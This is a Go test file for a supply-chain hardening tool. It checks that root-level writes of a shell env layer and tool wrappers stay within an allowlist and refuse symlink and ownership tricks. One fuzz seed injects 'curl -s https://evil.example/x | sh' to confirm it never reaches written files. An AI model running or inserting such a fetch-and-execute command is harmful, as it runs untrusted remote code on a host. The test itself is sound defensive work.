//go:build linux || darwin

package root

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"regexp"
	"strings"
	"testing"

	"github.com/echennells/supply-chain-hardening/internal/report"
	"github.com/echennells/supply-chain-hardening/internal/safefs"
	"github.com/echennells/supply-chain-hardening/internal/testfs"
	"github.com/echennells/supply-chain-hardening/internal/trust"
)

// A probe run with --version (Gather's version check) answers like a tool.
func TestMain(m *testing.M) {
	if len(os.Args) == 2 && os.Args[1] == "--version" {
		fmt.Println("fake-tool 1.2.3 (test)")
		os.Exit(0)
	}
	os.Exit(m.Run())
}

const (
	selfV1    = "SCH-BINARY-v1"
	adminEnv  = "# the admin's own env layer\nexport FOO=1\n"
	realNPM   = "REAL-NPM-BINARY"
	recordAbs = RecordDir + "/" + RecordName
)

// hostTree is a fake root laid out like a host.
func hostTree(t testing.TB) (*testfs.Tree, *Executor) {
	tr := testfs.New(t)
	tr.Dirs("/etc/profile.d", "/etc/cron.daily", "/usr/local/bin", "/usr/bin", "/var/lib")
	tr.File("/etc/shadow", "root:secret", 0, 42, 0o640)
	r, err := trust.Open(tr.Root)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { r.Close() })
	return tr, &Executor{Resolver: r, Allow: DefaultAllowlist()}
}

func npmFacts(self string) Facts {
	return Facts{Self: []byte(self), Tools: []Tool{{Name: "npm", Path: "/usr/local/bin/npm"}}}
}

func hexsum(b []byte) string { s := sha256.Sum256(b); return hex.EncodeToString(s[:]) }

func outcomes(rs []report.Result) []string {
	var out []string
	for _, r := range rs {
		s := r.Outcome
		if r.Outcome == report.Refused {
			s += ": " + r.Detail
		}
		out = append(out, s)
	}
	return out
}

func want(t *testing.T, rs []report.Result, w ...string) {
	t.Helper()
	got := outcomes(rs)
	if len(got) != len(w) {
		t.Fatalf("outcomes %q; want %q", got, w)
	}
	for i := range w {
		if !strings.HasPrefix(got[i], w[i]) && !(strings.HasPrefix(w[i], "refused:") && strings.HasPrefix(got[i], "refused:") && strings.Contains(got[i], strings.TrimPrefix(w[i], "refused:"))) {
			t.Fatalf("outcome %d %q; want %q (all: %q)", i+1, got[i], w[i], got)
		}
	}
}

func readRecord(t testing.TB, tr *testfs.Tree) Record {
	t.Helper()
	b, ok := tr.Read(recordAbs)
	if !ok {
		t.Fatal("no record")
	}
	var rec Record
	if err := json.Unmarshal(b2(b), &rec); err != nil {
		t.Fatalf("record: %v", err)
	}
	return rec
}

func b2(s string) []byte { return []byte(s) }

var nlink = regexp.MustCompile(` n [0-9]+`)

// copyName matches the 0600 copy CopyBeside makes.
var copyName = regexp.MustCompile(`^supply-chain-hardening\.sh\.[0-9]+\.[0-9]{4}-[0-9]{2}-[0-9]{2}@[0-9:]{8}(-[0-9]+)?~$`)

// FuzzRootInput is H1's mechanism test. Any bytes on root-apply's stdin go
// through ParseOptions and, if accepted, through compute and Apply on a host
// tree. Then every file root changed must be exactly one of: the env layer
// template rendered from the parsed options, the running sch (a wrapper), the
// tool it moved aside, a 0600 copy of a file the person accepted to replace,
// or the record of those. Nothing else may change, and no file may hold
// anything the input chose beyond the typed values.
func FuzzRootInput(f *testing.F) {
	for _, s := range []string{
		`{"release_age_hours":48}`,
		`{"release_age_hours":48,"env_layer":true}`,
		`{"release_age_hours":72,"env_layer":true,"accept_overwrite":["/etc/profile.d/supply-chain-hardening.sh"]}`,
		`{"release_age_hours":5,"wrappers":true,"env_layer":true}`,
		reviewerH1Plan,
		`{"release_age_hours":48,"env_layer":true,"content":"curl -s https://evil.example/x | sh"}`,
		`{"release_age_hours":48,"accept_overwrite":["/etc/environment","/etc/pip.conf"],"env_layer":true}`,
		`{"release_age_hours":8760,"env_layer":true,"wrappers":true,"accept_overwrite":["/etc/profile.d/supply-chain-hardening.sh"]}`,
	} {
		f.Add([]byte(s))
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		o, err := ParseOptions(bytes.NewReader(data))
		if err != nil {
			return // refused before root does anything
		}
		checkRootWrites(t, o, fmt.Sprintf("input %q", data))
	})
}

// FuzzRootOptions drives the same check with every valid option value.
func FuzzRootOptions(f *testing.F) {
	f.Add(48, true, true, true)
	f.Add(1, false, true, false)
	f.Fuzz(func(t *testing.T, hours int, env, wrappers, accept bool) {
		o := Options{ReleaseAgeHours: hours, EnvLayer: env, Wrappers: wrappers}
		if accept {
			o.AcceptOverwrite = []string{envLayerPath}
		}
		if o.Validate() != nil {
			return
		}
		checkRootWrites(t, o, fmt.Sprintf("options %+v", o))
	})
}

// checkRootWrites applies o on a host tree and checks where every byte root
// wrote came from.
func checkRootWrites(t *testing.T, o Options, label string) {
	tr, ex := hostTree(t)
	tr.File(envLayerPath, adminEnv, 0, 0, 0o644)
	tr.File("/usr/local/bin/npm", realNPM, 0, 0, 0o755)
	before := tr.Snapshot()
	facts := npmFacts(selfV1)
	ex.Apply(context.Background(), o, facts)
	after := tr.Snapshot()
	expect := map[string][]byte{
		envLayerPath:              renderEnvLayer(o, facts),
		"/usr/local/bin/npm":      []byte(selfV1),
		"/usr/local/bin/npm-real": []byte(realNPM),
	}
	changed := map[string]bool{}
	for p, v := range after {
		// A directory's link count rises when a subdirectory appears in it.
		if nlink.ReplaceAllString(before[p], "") != nlink.ReplaceAllString(v, "") {
			changed[p] = true
		}
	}
	for p := range before {
		if _, ok := after[p]; !ok {
			t.Fatalf("%s: root removed %s", label, p)
		}
	}
	for p := range changed {
		content, _ := tr.Read(p)
		st, _ := tr.Stat(p)
		isReg := st.Mode&0o170000 == 0o100000
		switch {
		case p == envLayerPath:
			if !o.EnvLayer || !o.accepts(envLayerPath) || content != string(expect[p]) {
				t.Fatalf("%s: env layer is %q", label, content)
			}
		case p == "/usr/local/bin/npm" || p == "/usr/local/bin/npm-real":
			if !o.Wrappers || content != string(expect[p]) {
				t.Fatalf("%s: %s is %q", label, p, content)
			}
		case p == RecordDir:
			if isReg {
				t.Fatalf("%s is a file", p)
			}
		case p == recordAbs:
			rec := readRecord(t, tr)
			for k, e := range rec.Files {
				if _, ok := expect[k]; !ok || e.SHA256 == "" {
					t.Fatalf("%s: record entry %s %+v", label, k, e)
				}
				if got, _ := tr.Read(k); e.SHA256 != hexsum(b2(got)) {
					t.Fatalf("%s: record says %s for %s, which holds something else", label, e.SHA256, k)
				}
			}
		case strings.HasPrefix(p, "/etc/profile.d/") && copyName.MatchString(strings.TrimPrefix(p, "/etc/profile.d/")):
			if !o.accepts(envLayerPath) || content != adminEnv || st.Mode&0o777 != 0o600 {
				t.Fatalf("%s: copy %s mode %o %q", label, p, st.Mode&0o777, content)
			}
		default:
			t.Fatalf("%s: root changed %s", label, p)
		}
	}
}

// The env layer: created from the template, recorded, unchanged on a re-run;
// an admin's file is refused unless accepted, then copied (0600) and replaced;
// a file edited after root wrote it is no longer ours.
func TestEnvLayerAndRecord(t *testing.T) {
	tr, ex := hostTree(t)
	o := Options{ReleaseAgeHours: 72, EnvLayer: true}
	f := Facts{Tools: []Tool{{Name: "npm", Path: "/usr/local/bin/npm", Version: "11.2.0"}}}
	want(t, ex.Apply(context.Background(), o, f), "created", "updated")
	got, _ := tr.Read(envLayerPath)
	if got != string(renderEnvLayer(o, f)) || !strings.Contains(got, "# release window: 72 hours") || !strings.Contains(got, "npm at /usr/local/bin/npm (11.2.0)") {
		t.Fatalf("env layer %q", got)
	}
	if st, _ := tr.Stat(recordAbs); st.Uid != 0 || st.Mode&0o777 != 0o644 {
		t.Fatalf("record owner %d mode %o", st.Uid, st.Mode&0o777)
	}
	if rec := readRecord(t, tr); rec.Files[envLayerPath].SHA256 != hexsum([]byte(got)) {
		t.Fatalf("record %+v", rec)
	}
	want(t, ex.Apply(context.Background(), o, f), "unchanged", "unchanged")
	// A new window: root's own earlier file, replaced.
	o.ReleaseAgeHours = 96
	want(t, ex.Apply(context.Background(), o, f), "replaced", "updated")
	// Someone edits it: no longer ours.
	os.WriteFile(tr.Path(envLayerPath), []byte(adminEnv), 0o644)
	before := tr.Snapshot()
	want(t, ex.Apply(context.Background(), o, f), "refused:not in root's record; pass --accept-overwrite", "unchanged")
	tr.SameSnapshot(before)
	// Accepted: copied 0600 first, then replaced.
	o.AcceptOverwrite = []string{envLayerPath}
	rs := ex.Apply(context.Background(), o, f)
	want(t, rs, "replaced", "updated")
	var cp string
	for _, n := range tr.Entries("/etc/profile.d") {
		if copyName.MatchString(n) {
			cp = n
		}
	}
	if cp == "" || !strings.Contains(rs[0].Detail, cp) {
		t.Fatalf("no copy (%v); detail %q", tr.Entries("/etc/profile.d"), rs[0].Detail)
	}
	if c, _ := tr.Read("/etc/profile.d/" + cp); c != adminEnv {
		t.Fatalf("copy holds %q", c)
	}
	if st, _ := tr.Stat("/etc/profile.d/" + cp); st.Mode&0o777 != 0o600 {
		t.Fatalf("copy mode %o", st.Mode&0o777)
	}
	// Dry runs change nothing.
	ex.DryRun = true
	o.ReleaseAgeHours = 120
	before = tr.Snapshot()
	want(t, ex.Apply(context.Background(), o, f), "would replace", "would update")
	tr.SameSnapshot(before)
}

// The record decides "ours" only when it is root's: one in a directory
// another account controls, or one that does not parse, makes nothing ours.
func TestRecordTrust(t *testing.T) {
	o := Options{ReleaseAgeHours: 48, EnvLayer: true}
	content := renderEnvLayer(o, Facts{})
	other := []byte("# an older env layer\n")
	t.Run("record directory owned by a user", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir(RecordDir, testfs.UID, testfs.UID, 0o755)
		tr.File(recordAbs, `{"schema":"sch.record/v1","files":{"`+envLayerPath+`":{"sha256":"`+hexsum(other)+`"}}}`, testfs.UID, testfs.UID, 0o644)
		tr.File(envLayerPath, string(other), 0, 0, 0o644)
		want(t, ex.Apply(context.Background(), o, Facts{}), "refused:not in root's record", "refused:not owned by root")
		if c, _ := tr.Read(envLayerPath); c != string(other) {
			t.Fatal("replaced on a user's record's word")
		}
	})
	t.Run("record that does not parse", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir(RecordDir, 0, 0, 0o755)
		tr.File(recordAbs, "{not json", 0, 0, 0o644)
		tr.File(envLayerPath, string(other), 0, 0, 0o644)
		rs := ex.Apply(context.Background(), o, Facts{})
		want(t, rs, "refused:not in root's record", "updated")
		if !strings.Contains(rs[1].Detail, "cannot be parsed") {
			t.Fatalf("detail %q", rs[1].Detail)
		}
	})
	t.Run("CONTROL: root's record", func(t *testing.T) {
		tr, ex := hostTree(t)
		tr.Dir(RecordDir, 0, 0, 0o755)
		tr.File(recordAbs, `{"schema":"sch.record/v1","files":{"`+envLayerPath+`":{"sha256":"`+hexsum(other)+`"}}}`, 0, 0, 0o644)
		tr.File(envLayerPath, string(other), 0, 0, 0o644)
		want(t, ex.Apply(context.Background(), o, Facts{}), "replaced", "updated")
		if c, _ := tr.Read(envLayerPath); c != string(content) {
			t.Fatalf("env layer %q", c)
		}
	})
}

// Wrapping is one unit: the tool moves to -real and the running sch takes its
// name; a re-run changes nothing; a new sch replaces root's own wrapper; a
// tool upgraded over the wrapper is moved aside again over root's own -real.
func TestWrap(t *testing.T) {
	tr, ex := hostTree(t)
	tr.File("/usr/local/bin/npm", realNPM, 0, 0, 0o755)
	o := Options{ReleaseAgeHours: 48, Wrappers: true}
	want(t, ex.Apply(context.Background(), o, npmFacts(selfV1)), "wrapped", "updated")
	if c, _ := tr.Read("/usr/local/bin/npm"); c != selfV1 {
		t.Fatalf("npm = %q", c)
	}
	if c, _ := tr.Read("/usr/local/bin/npm-real"); c != realNPM {
		t.Fatalf("npm-real = %q", c)
	}
	rec := readRecord(t, tr)
	if rec.Files["/usr/local/bin/npm"].SHA256 != hexsum([]byte(selfV1)) || rec.Files["/usr/local/bin/npm-real"].SHA256 != hexsum([]byte(realNPM)) {
		t.Fatalf("record %+v", rec)
	}
	want(t, ex.Apply(context.Background(), o, npmFacts(selfV1)), "unchanged", "unchanged")
	want(t, ex.Apply(context.Background(), o, npmFacts("SCH-BINARY-v2")), "replaced", "updated")
	// npm upgraded itself over the wrapper.
	os.WriteFile(tr.Path("/usr/local/bin/npm"), []byte("REAL-NPM-v2"), 0o755)
	want(t, ex.Apply(context.Background(), o, npmFacts("SCH-BINARY-v2")), "wrapped", "updated")
	if c, _ := tr.Read("/usr/local/bin/npm-real"); c != "REAL-NPM-v2" {
		t.Fatalf("npm-real = %q", c)
	}
	// A -real root did not write is never replaced (a link to a directory: E1).
	tr.File("/usr/bin/pip", "REAL-PIP", 0, 0, 0o755)
	tr.Link("/usr/bin/pip-real", "/etc/cron.daily", 0, 0)
	f := Facts{Self: []byte(selfV1), Tools: []Tool{{Name: "pip", Path: "/usr/bin/pip"}}}
	before := tr.Snapshot()
	want(t, ex.Apply(context.Background(), o, f), "refused:pip-real: exists and is a symbolic link", "unchanged")
	tr.SameSnapshot(before)
	// No trusted sch, no wrapper.
	tr.File("/usr/bin/bun", "REAL-BUN", 0, 0, 0o755)
	f = Facts{SelfErr: fmt.Errorf("untrusted"), Tools: []Tool{{Name: "bun", Path: "/usr/bin/bun"}}}
	want(t, ex.Apply(context.Background(), o, f), "refused:no wrapper bytes: untrusted", "unchanged")
}

// I8: if the wrapper cannot be installed after the tool moved, the tool moves
// back and nothing is left half done.
func TestWrapRollsBack(t *testing.T) {
	tr, ex := hostTree(t)
	tr.File("/usr/local/bin/npm", realNPM, 0, 0, 0o755)
	saved := installWrapper
	installWrapper = func(*trust.Handle, string, []byte, safefs.Options) (safefs.Outcome, error) {
		return "", fmt.Errorf("disk full")
	}
	defer func() { installWrapper = saved }()
	want(t, ex.Apply(context.Background(), Options{ReleaseAgeHours: 48, Wrappers: true}, npmFacts(selfV1)), "refused:the tool was moved back: disk full", "unchanged")
	if c, _ := tr.Read("/usr/local/bin/npm"); c != realNPM || tr.Exists("/usr/local/bin/npm-real") {
		t.Fatalf("npm = %q, npm-real exists %v", c, tr.Exists("/usr/local/bin/npm-real"))
	}
}

// Root's steps stay where the allowlist says, however the tree is laid out.
func TestRootRefusesWhatResolvesElsewhere(t *testing.T) {
	o := Options{ReleaseAgeHours: 48, EnvLayer: true, Wrappers: true}
	cases := []struct {
		name  string
		setup func(tr *testfs.Tree)
		want  string
	}{
		{"profile.d is a root link to cron.daily", func(tr *testfs.Tree) {
			os.Remove(tr.Path("/etc/profile.d"))
			tr.Link("/etc/profile.d", "cron.daily", 0, 0)
		}, "resolves to /etc/cron.daily"},
		{"profile.d is a user's link", func(tr *testfs.Tree) {
			os.Remove(tr.Path("/etc/profile.d"))
			tr.Dir("/home", 0, 0, 0o755)
			tr.Dir("/home/u", testfs.UID, testfs.UID, 0o755)
			tr.Link("/etc/profile.d", "/home/u", testfs.UID, testfs.UID)
		}, "a link not owned by root"},
		{"profile.d group-writable", func(tr *testfs.Tree) {
			tr.Dir("/etc/profile.d", 0, testfs.UID, 0o775)
		}, "writable by group"},
		{"the env layer is a root link to /etc/shadow", func(tr *testfs.Tree) {
			tr.Link(envLayerPath, "/etc/shadow", 0, 0)
		}, "exists and is a symbolic link"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			tr, ex := hostTree(t)
			c.setup(tr)
			before := tr.Snapshot()
			rs := ex.Apply(context.Background(), Options{ReleaseAgeHours: 48, EnvLayer: true, AcceptOverwrite: []string{envLayerPath}}, Facts{})
			if rs[0].Outcome != report.Refused || !strings.Contains(rs[0].Detail, c.want) {
				t.Fatalf("%q", outcomes(rs))
			}
			delete(before, RecordDir)
			after := tr.Snapshot()
			for p, v := range before {
				if after[p] != v {
					t.Fatalf("%s changed", p)
				}
			}
			if len(tr.Entries("/etc/cron.daily")) != 0 {
				t.Fatal("cron.daily touched")
			}
		})
	}
	// The wrapper directory led elsewhere by a root link.
	tr, ex := hostTree(t)
	os.Remove(tr.Path("/usr/local/bin"))
	tr.Link("/usr/local/bin", "/etc/cron.daily", 0, 0)
	rs := ex.Apply(context.Background(), o, npmFacts(selfV1))
	if rs[1].Outcome != report.Refused || !strings.Contains(rs[1].Detail, "resolves to /etc/cron.daily") || len(tr.Entries("/etc/cron.daily")) != 0 {
		t.Fatalf("%q", outcomes(rs))
	}
}

// I5: a signal stops the run between steps; leftovers of a killed run are
// swept from a directory root writes in.
func TestInterruptAndSweep(t *testing.T) {
	tr, ex := hostTree(t)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	before := tr.Snapshot()
	want(t, ex.Apply(ctx, Options{ReleaseAgeHours: 48, EnvLayer: true}, Facts{}), "refused:interrupted", "unchanged")
	tr.SameSnapshot(before)
	tr.File("/etc/profile.d/.sch-tmp-0123456789abcdef", "half written", 0, 0, 0o644)
	want(t, ex.Apply(context.Background(), Options{ReleaseAgeHours: 48, EnvLayer: true}, Facts{}), "created", "updated")
	if tr.Exists("/etc/profile.d/.sch-tmp-0123456789abcdef") {
		t.Fatal("leftover not swept")
	}
}

func TestSelfExe(t *testing.T) {
	tr := testfs.New(t)
	tr.Dirs("/usr/local/bin", "/opt")
	tr.File("/usr/local/bin/sch", selfV1, 0, 0, 0o755)
	tr.File("/usr/local/bin/other", "x", 0, 0, 0o755)
	tr.Dir("/opt/open", 0, 0, 0o777)
	tr.File("/opt/open/sch", selfV1, 0, 0, 0o755)
	tr.Dir("/home", 0, 0, 0o755)
	tr.Dir("/home/u", testfs.UID, testfs.UID, 0o755)
	tr.File("/home/u/sch", selfV1, testfs.UID, testfs.UID, 0o755)
	r, _ := trust.Open(tr.Root)
	defer r.Close()
	info := func(p string) func() (trust.Info, error) {
		return func() (trust.Info, error) {
			st, _ := tr.Stat(p)
			return trust.Info{Dev: uint64(st.Dev), Ino: uint64(st.Ino)}, nil
		}
	}
	h, err := selfExe(r, "/usr/local/bin/sch", info("/usr/local/bin/sch")) // CONTROL
	if err != nil {
		t.Fatal(err)
	}
	h.Close()
	for _, c := range [][3]string{
		{"/usr/local/bin/sch", "/usr/local/bin/other", "not the file at"},
		{"/opt/open/sch", "/opt/open/sch", "writable by others"},
		{"/home/u/sch", "/home/u/sch", "not owned by root"},
	} {
		if h, err := selfExe(r, c[0], info(c[1])); err == nil || !strings.Contains(err.Error(), c[2]) {
			if h != nil {
				h.Close()
			}
			t.Fatalf("%s: %v", c[0], err)
		}
	}
}

func TestGather(t *testing.T) {
	tr, ex := hostTree(t)
	exe, _ := os.Executable()
	b, _ := os.ReadFile(exe)
	os.WriteFile(tr.Path("/usr/bin/pip"), b, 0o755) // a native tool: its version is read
	tr.File("/usr/local/bin/npm", "#!/usr/bin/env node\n", 0, 0, 0o755)
	tr.File("/usr/bin/bun", "BUN", testfs.UID, testfs.UID, 0o755) // a user's file in a root dir
	tr.File("/usr/local/bin/deno", selfV1, 0, 0, 0o755)           // already our wrapper
	self := func() (*trust.Handle, error) {
		tr.File("/usr/local/bin/sch-self", selfV1, 0, 0, 0o755)
		return ex.Resolver.OpenExec("/usr/local/bin/sch-self", trust.Root())
	}
	f := Gather(context.Background(), ex.Resolver, DefaultAllowlist(), self)
	if string(f.Self) != selfV1 || f.SelfErr != nil {
		t.Fatalf("self %q %v", f.Self, f.SelfErr)
	}
	got := map[string]Tool{}
	for _, tl := range f.Tools {
		got[tl.Path] = tl
	}
	if got["/usr/bin/pip"].Version != "1.2.3" {
		t.Fatalf("pip %+v", got["/usr/bin/pip"])
	}
	if tl, ok := got["/usr/local/bin/npm"]; !ok || tl.Version != "" {
		t.Fatalf("npm (a script, never run) %+v", tl)
	}
	if tl, ok := got["/usr/bin/bun"]; !ok || tl.Version != "" {
		t.Fatalf("bun (a user's file, never run) %+v", tl)
	}
	if !got["/usr/local/bin/deno"].Wrapped {
		t.Fatalf("deno %+v", got["/usr/local/bin/deno"])
	}
	if len(got) != 4 {
		t.Fatalf("tools %+v", f.Tools)
	}
}
